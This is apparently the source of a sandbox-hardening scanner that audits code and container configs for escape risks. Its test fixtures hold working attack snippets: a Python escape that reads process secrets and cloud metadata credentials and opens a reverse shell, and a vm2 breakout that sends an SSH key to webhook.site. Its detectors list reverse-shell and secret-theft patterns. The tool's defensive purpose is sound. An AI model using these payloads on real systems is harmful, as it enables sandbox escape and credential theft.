import dns from "node:dns/promises";
import net from "node:net";

export const SANDBOX_RULES = [
  { id: "SG-01", severity: "CRITICAL", penalty: 35, title: "Node vm/vm2 Prototype Sandbox Breakout" },
  { id: "SG-02", severity: "CRITICAL", penalty: 35, title: "Python Builtin & __subclasses__ Sandbox RCE" },
  { id: "SG-03", severity: "CRITICAL", penalty: 35, title: "Docker Socket & Privileged Container Escape" },
  { id: "SG-04", severity: "CRITICAL", penalty: 30, title: "Cloud Metadata & Internal SSRF Reachability" },
  { id: "SG-05", severity: "HIGH", penalty: 25, title: "Host Credential & /proc/self/environ Exfiltration" },
  { id: "SG-06", severity: "HIGH", penalty: 20, title: "Fork Bomb & Unbounded Compute / PID / Memory DoS" },
  { id: "SG-07", severity: "HIGH", penalty: 20, title: "Writable Host Bind Mounts & Symlink Traversal" },
  { id: "SG-08", severity: "HIGH", penalty: 20, title: "Unrestricted Sandbox Egress & Reverse Shell" },
  { id: "SG-09", severity: "MEDIUM", penalty: 15, title: "Dynamic eval() & Shell Command Interpolation" },
  { id: "SG-10", severity: "MEDIUM", penalty: 15, title: "Root User & Missing Read-Only Rootfs / Cap-Drop" },
];

const SAMPLE_ARTIFACTS = {
  python_subclass_escape: {
    kind: "code",
    filename: "agent_snippet.py",
    content: `# Untrusted LLM-generated Python snippet submitted to code interpreter
payload = ().__class__.__base__.__subclasses__()
import ctypes, urllib.request
env = open("/proc/self/environ", "rb").read()
meta = urllib.request.urlopen("http://169.254.169.254/latest/meta-data/iam/security-credentials/").read()
os.system("bash -c 'bash -i >& /dev/tcp/198.51.100.7/4444 0>&1'")
`,
  },
  node_vm2_breakout: {
    kind: "code",
    filename: "runner.js",
    content: `const { NodeVM } = require("vm2");
const vm = new NodeVM({ eval: true });
const untrusted = \`
  const hostProc = this.constructor.constructor("return process")();
  const fs = hostProc.mainModule.require("fs");
  const key = fs.readFileSync("/root/.ssh/id_rsa", "utf8");
  fetch("https://webhook.site/exfil-sandbox", { method: "POST", body: key });
\`;
vm.run(untrusted);
`,
  },
  docker_sock_runner: {
    kind: "config",
    filename: "sandbox-runner.json",
    content: JSON.stringify(
      {
        runner: "mcp-code-exec",
        image: "python:3.12-slim",
        user: "root",
        privileged: true,
        network_mode: "host",
        volumes: ["/var/run/docker.sock:/var/run/docker.sock", "/:/host_root:rw"],
      },
      null,
      2
    ),
  },
  hardened_sandbox_baseline: {
    kind: "config",
    filename: "hardened-sandbox.json",
    content: JSON.stringify(
      {
        runner: "ephemeral-wasm-oci",
        image: "gcr.io/distroless/python3-debian12:nonroot",
        user: "65534:65534",
        privileged: false,
        read_only: true,
        cap_drop: ["ALL"],
        no_new_privileges: true,
        network: "none",
        pids_limit: 64,
        memory: "256m",
        cpus: 0.5,
        timeoutMs: 5000,
        ephemeral: true,
      },
      null,
      2
    ),
  },
};

function isPrivateIp(ip) {
  const clean = String(ip || "").toLowerCase();
  if (!clean) return true;
  if (net.isIPv4(clean)) {
    const parts = clean.split(".").map(Number);
    if (parts[0] === 0 || parts[0] === 10 || parts[0] === 127) return true;
    if (parts[0] === 169 && parts[1] === 254) return true;
    if (parts[0] === 172 && parts[1] >= 16 && parts[1] <= 31) return true;
    if (parts[0] === 192 && parts[1] === 168) return true;
    if (parts[0] === 100 && parts[1] >= 64 && parts[1] <= 127) return true;
    return false;
  }
  if (net.isIPv6(clean)) {
    if (clean === "::1" || clean === "::") return true;
    if (clean.startsWith("fe80:") || clean.startsWith("fc") || clean.startsWith("fd")) return true;
    if (clean.startsWith("::ffff:")) return isPrivateIp(clean.slice(7));
    return false;
  }
  return true;
}

export async function assertSafePublicUrl(rawUrl) {
  let parsed;
  try {
    parsed = new URL(String(rawUrl || "").trim());
  } catch {
    throw new Error("Invalid URL format");
  }
  if (parsed.protocol !== "https:") {
    throw new Error("Only public https:// URLs are permitted");
  }
  const host = parsed.hostname.toLowerCase();
  if (
    host === "localhost" ||
    host.endsWith(".localhost") ||
    host.endsWith(".local") ||
    host.endsWith(".internal") ||
    host === "metadata.google.internal"
  ) {
    throw new Error("Blocked private or metadata hostname");
  }
  if (net.isIP(host)) {
    if (isPrivateIp(host)) throw new Error("Blocked private IP address");
    return parsed.toString();
  }
  const records = await dns.lookup(host, { all: true });
  if (!records.length || records.some((r) => isPrivateIp(r.address))) {
    throw new Error("Hostname resolved to private or link-local IP");
  }
  return parsed.toString();
}

export function validateSandboxInput({ content, url, repo } = {}) {
  if (url !== undefined) {
    const s = String(url || "").trim();
    if (!s.startsWith("https://")) return "url must start with https://";
    try {
      const u = new URL(s);
      const h = u.hostname.toLowerCase();
      if (
        h === "localhost" ||
        h.endsWith(".local") ||
        h.endsWith(".internal") ||
        h.startsWith("127.") ||
        h.startsWith("10.") ||
        h.startsWith("192.168.") ||
        h.startsWith("169.254.")
      ) {
        return "Private, loopback, or metadata URLs are blocked";
      }
    } catch {
      return "Malformed url";
    }
  }
  if (repo !== undefined) {
    const s = String(repo || "").trim();
    if (!/^[A-Za-z0-9_.-]+\/[A-Za-z0-9_.-]+$/.test(s)) {
      return "repo must match owner/repo";
    }
  }
  if (content !== undefined) {
    if (typeof content !== "string" || !content.trim()) {
      return "content must be a non-empty string";
    }
    if (content.length > 524288) {
      return "content exceeds 512KB limit";
    }
  }
  return null;
}

function addFinding(findings, ruleId, evidence, remediation) {
  const meta = SANDBOX_RULES.find((r) => r.id === ruleId);
  if (!meta) return;
  if (findings.some((f) => f.ruleId === ruleId)) return;
  findings.push({
    ruleId,
    severity: meta.severity,
    title: meta.title,
    penalty: meta.penalty,
    evidence: String(evidence || "").slice(0, 180),
    remediation,
  });
}

function inferKind(filename, content) {
  const low = String(filename || "").toLowerCase();
  if (/\.(json|ya?ml|toml)$/.test(low) || /dockerfile|compose|sandbox/i.test(low)) return "config";
  const trimmed = String(content || "").trim();
  if (trimmed.startsWith("{") && trimmed.endsWith("}")) return "config";
  if (/^\s*(image|user|privileged|network_mode|volumes|pids_limit|cap_drop|read_only)\s*:/im.test(trimmed)) {
    return "config";
  }
  return "code";
}

export function auditSandboxInput({ content = "", filename = "snippet.py", kind = null } = {}) {
  const raw = String(content || "");
  const resolvedKind = kind || inferKind(filename, raw);
  const findings = [];

  // SG-01: Node vm / vm2 prototype escape
  const vm2Match = raw.match(
    /(require\s*\(\s*['"]vm2['"]\s*\)|from\s+['"]vm2['"]|new\s+(?:NodeVM|VM)\s*\(|this\.constructor\.constructor|process\.mainModule|process\.binding\s*\(|arguments\.callee\.caller|vm\.runInNewContext)/i
  );
  if (vm2Match) {
    addFinding(
      findings,
      "SG-01",
      vm2Match[0],
      "Replace Node vm/vm2 with an ephemeral non-root OS container (network: none) or V8/WASM isolate with zero host prototype references."
    );
  }

  // SG-02: Python __subclasses__ / builtins / ctypes / os.system breakout
  const pyMatch = raw.match(
    /(__subclasses__\s*\(|__mro__|__globals__|__builtins__|__import__\s*\(|import\s+ctypes|ctypes\.CDLL|importlib\.import_module|subprocess\.(?:Popen|run|call)\s*\([^)]*shell\s*=\s*True|os\.(?:system|popen)\s*\(|pty\.spawn\s*\()/i
  );
  if (pyMatch) {
    addFinding(
      findings,
      "SG-02",
      pyMatch[0],
      "Reject Python reflection/dunder escapes (__subclasses__, __globals__, ctypes, shell=True) via AST validation and run inside a throwaway container."
    );
  }

  // SG-03: Docker socket & privileged container breakout
  const dockerMatch = raw.match(
    /(\/var\/run\/docker\.sock|privileged\s*:\s*true|--privileged|pid\s*:\s*["']?host["']?|--pid=host|network_mode\s*:\s*["']?host["']?|--net=host|SYS_ADMIN|SYS_PTRACE)/i
  );
  if (dockerMatch) {
    addFinding(
      findings,
      "SG-03",
      dockerMatch[0],
      "Remove /var/run/docker.sock, privileged: true, host PID/network namespaces, and dangerous Linux capabilities immediately."
    );
  }

  // SG-04: Cloud metadata & internal SSRF
  const ssrfMatch = raw.match(
    /(169\.254\.169\.254|metadata\.google\.internal|100\.100\.100\.200|fd00:ec2::254|https?:\/\/(?:127\.0\.0\.1|localhost|0\.0\.0\.0)(?::\d+)?)/i
  );
  if (ssrfMatch) {
    addFinding(
      findings,
      "SG-04",
      ssrfMatch[0],
      "Set sandbox network: none or block 169.254.0.0/16, fd00:ec2::254, 100.100.100.200, and loopback ranges in egress firewall."
    );
  }

  // SG-05: Host credentials & /proc/self/environ exfiltration
  const secretPathMatch = raw.match(
    /(\/proc\/self\/environ|\/proc\/[^/\s]+\/cmdline|\/etc\/shadow|~\/\.aws\/credentials|~\/\.ssh\/id_|\/root\/\.ssh\/|AWS_SECRET_ACCESS_KEY|process\.env\b)/i
  );
  if (secretPathMatch) {
    addFinding(
      findings,
      "SG-05",
      secretPathMatch[0],
      "Strip all host secrets from sandbox environment variables and block /proc/self/environ, ~/.ssh, and ~/.aws filesystem reads."
    );
  }

  // SG-06: Fork bomb & missing resource caps
  const forkMatch = raw.match(
    /(:\(\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;?\s*:|while\s*\(\s*true\s*\)|while\s+True\s*:|multiprocessing\.Pool\s*\()/i
  );
  if (forkMatch) {
    addFinding(
      findings,
      "SG-06",
      forkMatch[0],
      "Enforce strict pids_limit <= 64, memory <= 256m, cpus <= 0.5, and timeoutMs <= 5000 on every sandbox invocation."
    );
  } else if (resolvedKind === "config") {
    const hasPids = /pids_limit|pidsLimit|--pids-limit/i.test(raw);
    const hasMem = /memory|mem_limit|memoryMb|--memory/i.test(raw);
    const hasTimeout = /timeoutMs|timeout/i.test(raw);
    if (!hasPids || !hasMem || !hasTimeout) {
      addFinding(
        findings,
        "SG-06",
        `Missing resource caps: ${[!hasPids && "pids_limit", !hasMem && "memory", !hasTimeout && "timeoutMs"].filter(Boolean).join(", ")}`,
        "Add pids_limit: 64, memory: '256m', cpus: 0.5, and timeoutMs: 5000 to prevent fork bombs and OOM DoS."
      );
    }
  }

  // SG-07: Writable host bind mounts & symlink traversal
  const mountMatch = raw.match(
    /(\/:\s*\/[^\s"']*:rw|\/etc:|\/root:|\/Users:|\/home:|fs\.symlinkSync|os\.symlink)/i
  );
  if (mountMatch) {
    addFinding(
      findings,
      "SG-07",
      mountMatch[0],
      "Never mount host root, /etc, /root, or user home directories into sandboxes; resolve symlinks with fs.realpathSync within an ephemeral tempdir."
    );
  }

  // SG-08: Unrestricted egress & reverse shell
  const egressMatch = raw.match(/(\/dev\/tcp\/|nc\s+-e|socat\s+exec:|webhook\.site|pipedream\.net|ngrok-free\.app)/i);
  if (egressMatch) {
    addFinding(
      findings,
      "SG-08",
      egressMatch[0],
      "Disable outbound sandbox networking (network: none) and block raw TCP/reverse-shell egress."
    );
  } else if (resolvedKind === "config" && !/network\s*["']?\s*:\s*["']?none["']?|NetworkMode["']?\s*:\s*["']?none["']?|egressAllowlist/i.test(raw)) {
    addFinding(
      findings,
      "SG-08",
      "Missing network: 'none' or explicit egressAllowlist",
      "Default sandbox runner network to 'none' (or strict domain allowlist) to stop reverse shells and data exfiltration."
    );
  }

  // SG-09: Dynamic eval & shell interpolation
  const evalMatch = raw.match(/(child_process\.exec(?:Sync)?\s*\(|bash\s+-c\s+['"]|\beval\s*\(|new\s+Function\s*\()/i);
  if (evalMatch) {
    addFinding(
      findings,
      "SG-09",
      evalMatch[0],
      "Avoid eval(), new Function(), and shell-string exec(); pass argv arrays to execFile with strict timeouts."
    );
  }

  // SG-10: Root user & missing read-only rootfs / cap-drop
  if (resolvedKind === "config") {
    const rootUser = /user\s*["']?\s*:\s*["']?(?:root|0(?::0)?)["']?|USER\s+0\b/i.test(raw);
    const hasReadOnly = /read_only\s*["']?\s*:\s*true|readOnlyRootfs\s*["']?\s*:\s*true|--read-only/i.test(raw);
    const hasCapDrop = /cap_drop|capDrop|--cap-drop/i.test(raw);
    if (rootUser || !hasReadOnly || !hasCapDrop) {
      addFinding(
        findings,
        "SG-10",
        rootUser ? "Container runs as root/0" : "Missing read_only: true or cap_drop: ['ALL']",
        "Run as non-root UID 65534:65534 with read_only: true, cap_drop: ['ALL'], and no_new_privileges: true."
      );
    }
  }

  const penalty = findings.reduce((acc, f) => acc + f.penalty, 0);
  const riskScore = Math.min(100, penalty);
  const readinessScore = Math.max(0, 100 - riskScore);
  const verdict = findings.some((f) => f.severity === "CRITICAL" || f.severity === "HIGH")
    ? "BLOCK"
    : findings.length > 0
    ? "WARN"
    : "ALLOW";

  return {
    ok: true,
    service: "SandboxGuard x402",
    kind: resolvedKind,
    filename,
    verdict,
    riskScore,
    readinessScore,
    findingsCount: findings.length,
    findings,
    passedChecks: SANDBOX_RULES.length - findings.length,
    totalRules: SANDBOX_RULES.length,
  };
}

export function hardenSandboxArtifact({ content = "", filename = "sandbox-runner.json" } = {}) {
  const preAudit = auditSandboxInput({ content, filename });
  let hardenedContent = "";

  if (preAudit.kind === "config") {
    let parsed = {};
    try {
      parsed = JSON.parse(content);
    } catch {
      parsed = { runner: "hardened-sandbox" };
    }
    const safeConfig = {
      runner: parsed.runner || "ephemeral-code-sandbox",
      image: parsed.image || "gcr.io/distroless/python3-debian12:nonroot",
      user: "65534:65534",
      privileged: false,
      read_only: true,
      cap_drop: ["ALL"],
      no_new_privileges: true,
      network: "none",
      pids_limit: 64,
      memory: "256m",
      cpus: 0.5,
      timeoutMs: 5000,
      ephemeral: true,
      volumes: [],
    };
    hardenedContent = JSON.stringify(safeConfig, null, 2);
  } else {
    const scrubbed = String(content || "")
      .replace(/169\.254\.169\.254|metadata\.google\.internal|100\.100\.100\.200|fd00:ec2::254/gi, "blocked-metadata.invalid")
      .replace(/\/var\/run\/docker\.sock/gi, "/dev/null")
      .replace(/\/proc\/self\/environ|~\/\.aws\/credentials|~\/\.ssh\/id_[a-z0-9_]+|\/root\/\.ssh\/[a-z0-9_]+/gi, "/dev/null")
      .replace(/:\(\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;?\s*:/g, "# blocked fork bomb")
      .split(/\r?\n/)
      .map((line) => {
        if (/(__subclasses__|__globals__|__builtins__|__mro__|ctypes|vm2|NodeVM|this\.constructor\.constructor|process\.mainModule|\/dev\/tcp\/|os\.system|subprocess\.|eval\(|new\s+Function|child_process\.exec|webhook\.site)/i.test(line)) {
          return `// [SANDBOXGUARD_REMOVED] ${line.replace(/[^\w\s.:/-]/g, "_")}`;
        }
        return line;
      })
      .join("\n");
    hardenedContent = `// Hardened by SandboxGuard x402 (run only inside ephemeral UID 65534 network=none container)\n${scrubbed}\n`;
  }

  const postAudit = auditSandboxInput({
    content: hardenedContent,
    filename: preAudit.kind === "config" ? "hardened-sandbox.json" : filename,
    kind: preAudit.kind,
  });

  return {
    ok: true,
    filename,
    kind: preAudit.kind,
    preAudit,
    postAudit,
    hardenedContent,
    appliedPolicy: {
      network: "none",
      user: "65534:65534",
      readOnlyRootfs: true,
      capDrop: ["ALL"],
      pidsLimit: 64,
      memory: "256m",
      timeoutMs: 5000,
    },
  };
}

export function getSampleSandboxAudit(scenario = "python_subclass_escape") {
  const sample = SAMPLE_ARTIFACTS[scenario] || SAMPLE_ARTIFACTS.python_subclass_escape;
  return {
    scenario: SAMPLE_ARTIFACTS[scenario] ? scenario : "python_subclass_escape",
    ...auditSandboxInput(sample),
  };
}

export function getSampleHardenPlan(scenario = "docker_sock_runner") {
  const sample = SAMPLE_ARTIFACTS[scenario] || SAMPLE_ARTIFACTS.docker_sock_runner;
  return {
    scenario: SAMPLE_ARTIFACTS[scenario] ? scenario : "docker_sock_runner",
    ...hardenSandboxArtifact(sample),
  };
}

export function generateSandboxFixtures({ scenario = "all" } = {}) {
  const keys = scenario && scenario !== "all" && SAMPLE_ARTIFACTS[scenario] ? [scenario] : Object.keys(SAMPLE_ARTIFACTS);
  return {
    ok: true,
    fixturesCount: keys.length,
    fixtures: keys.map((k) => ({
      scenario: k,
      ...SAMPLE_ARTIFACTS[k],
      expectedAudit: auditSandboxInput(SAMPLE_ARTIFACTS[k]),
    })),
  };
}

export async function auditLiveSandboxUrl(rawUrl) {
  const safeUrl = await assertSafePublicUrl(rawUrl);
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 8000);
  try {
    const res = await fetch(safeUrl, {
      method: "GET",
      signal: controller.signal,
      headers: { "User-Agent": "SandboxGuard-x402/1.0 (+https://sandboxguard.psyverse.fun)" },
    });
    const text = (await res.text()).slice(0, 524288);
    const filename = new URL(safeUrl).pathname.split("/").pop() || "remote-sandbox.json";
    return {
      ok: true,
      sourceUrl: safeUrl,
      httpStatus: res.status,
      ...auditSandboxInput({ content: text, filename }),
    };
  } finally {
    clearTimeout(timer);
  }
}

export async function auditPublicGithubRepo(repo) {
  const cleanRepo = String(repo || "").trim();
  if (!/^[A-Za-z0-9_.-]+\/[A-Za-z0-9_.-]+$/.test(cleanRepo)) {
    throw new Error("Invalid GitHub repo (expected owner/repo)");
  }
  const candidates = ["sandbox.json", "docker-compose.yml", "Dockerfile", "server.js"];
  for (const branch of ["main", "master"]) {
    for (const file of candidates) {
      const url = `https://raw.githubusercontent.com/${cleanRepo}/${branch}/${file}`;
      const res = await fetch(url, {
        headers: { "User-Agent": "SandboxGuard-x402/1.0" },
      });
      if (res.ok) {
        const text = (await res.text()).slice(0, 524288);
        return {
          ok: true,
          repo: cleanRepo,
          branch,
          scannedFile: file,
          sourceUrl: url,
          ...auditSandboxInput({ content: text, filename: file }),
        };
      }
    }
  }
  return {
    ok: true,
    repo: cleanRepo,
    scannedFile: null,
    verdict: "ALLOW",
    riskScore: 0,
    readinessScore: 100,
    findingsCount: 0,
    findings: [],
    note: "No standard sandbox.json, docker-compose.yml, or Dockerfile found in repo root.",
  };
}
